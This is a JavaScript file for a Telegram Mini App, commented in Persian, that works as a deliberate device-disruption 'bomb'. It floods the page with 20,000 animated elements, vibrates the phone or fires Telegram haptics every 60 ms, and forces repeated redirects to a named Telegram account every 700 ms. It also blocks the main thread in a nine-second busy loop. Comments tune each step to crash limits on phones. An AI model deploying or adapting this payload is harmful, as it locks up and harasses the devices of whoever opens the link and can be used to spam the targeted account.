'use strict';

/* ============ تنظیمات ============ */
const CFG = {
  USER: 'veniceai',          // بدون @ و بدون https://t.me/
  BOMB_COUNT: 20000,         // تعداد نود — بالای ۳۰k کشته می‌شوی
  JUMP_EVERY: 700,           // ms — کمتر از ۳۵۰ روی iOS drop می‌شود
  JUMP_FIRST_AT: 1200,       // اول انفجار دیده شود، بعد پرش
  HAPTIC_EVERY: 60,          // ms — کف iOS
  FREEZE_AT: 6000,           // ms
  FREEZE_FOR: 9000           // ms
};

const tg = window.Telegram?.WebApp;
const $ = id => document.getElementById(id);
const setState = s => { $('state').textContent = s; };

/* ============ اینیت تلگرام ============ */
if (tg) {
  tg.ready();
  tg.expand();
  if (tg.isVersionAtLeast?.('7.7')) tg.disableVerticalSwipes();
  tg.BackButton?.show();
  tg.BackButton?.onClick(() => tg.close());
  tg.onEvent?.('themeChanged', applyTheme);
  applyTheme();
} else {
  setState('not-in-telegram');
}

function applyTheme() {
  const p = tg?.themeParams || {};
  const r = document.documentElement.style;
  if (p.bg_color)     r.setProperty('--bg', p.bg_color);
  if (p.text_color)   r.setProperty('--fg', p.text_color);
  if (p.button_color) r.setProperty('--accent', p.button_color);
}

/* ============ ۱. انفجار DOM ============ */
const frag = document.createDocumentFragment();
for (let i = 0; i < CFG.BOMB_COUNT; i++) {
  const d = document.createElement('div');
  d.className = 'p';
  d.style.left = (Math.random() * 100).toFixed(2) + '%';
  d.style.top  = (Math.random() * 100).toFixed(2) + '%';
  d.style.animationDelay    = (-Math.random() * 3).toFixed(2) + 's';
  d.style.animationDuration = (0.4 + Math.random() * 2).toFixed(2) + 's';
  frag.appendChild(d);
}
document.body.appendChild(frag);   // یک reflow، نه n تا

/* ============ ۲. ویبره ============ */
const canVib = typeof navigator.vibrate === 'function';
let vibTimer = null;

function buzz() {
  if (canVib) {
    navigator.vibrate([0, 400, 120, 400, 120, 400]);
  } else {
    // iOS: navigator.vibrate وجود ندارد → هپتیک تلگرام
    tg?.HapticFeedback?.impactOccurred('heavy');
    tg?.HapticFeedback?.notificationOccurred('error');
  }
}
function startVib() { if (!vibTimer) vibTimer = setInterval(buzz, CFG.HAPTIC_EVERY); }
function stopVib()  { clearInterval(vibTimer); vibTimer = null; }

/* ============ ۳. حلقه‌ی پرش ============ */
const BASE = 'https://t.me/' + CFG.USER;
let jumps = 0, jumpTimer = null, watchdog = null;

function bang() {
  jumps++;
  $('count').textContent = jumps;
  const u = BASE + '?x=' + jumps;      // پارامتر یکتا: ناوبری همیشه «جدید»

  try { tg?.openTelegramLink(u); } catch {}
  try { location.href = 'tg://resolve?domain=' + CFG.USER + '&start=x' + jumps; } catch {}
  try { window.open(BASE, '_blank'); } catch {}

  clearTimeout(watchdog);
  watchdog = setTimeout(() => {
    if (document.hidden) return;       // پرید
    try { tg?.openLink(BASE, { try_instant_view: false }); } catch {}
    try { location.replace(BASE + '?retry=' + jumps); } catch {}
  }, 1200);
}

/* ============ ۴. فریز ============ */
function freeze(ms) {
  setState('frozen');
  stopVib();
  const t0 = performance.now();
  while (performance.now() - t0 < ms) {
    document.body.appendChild(document.createElement('div'));
  }
  setState('running');
  startVib();
}

/* ============ ارکستراسیون ============ */
setState('running');
startVib();

setTimeout(() => {
  bang();
  jumpTimer = setInterval(bang, CFG.JUMP_EVERY);
}, CFG.JUMP_FIRST_AT);

setTimeout(() => freeze(CFG.FREEZE_FOR), CFG.FREEZE_AT);

/* وقتی اپ می‌رود بک‌گراند، دست کاربر را نسوزان */
document.addEventListener('visibilitychange', () => {
  if (document.hidden) stopVib();
  else startVib();
});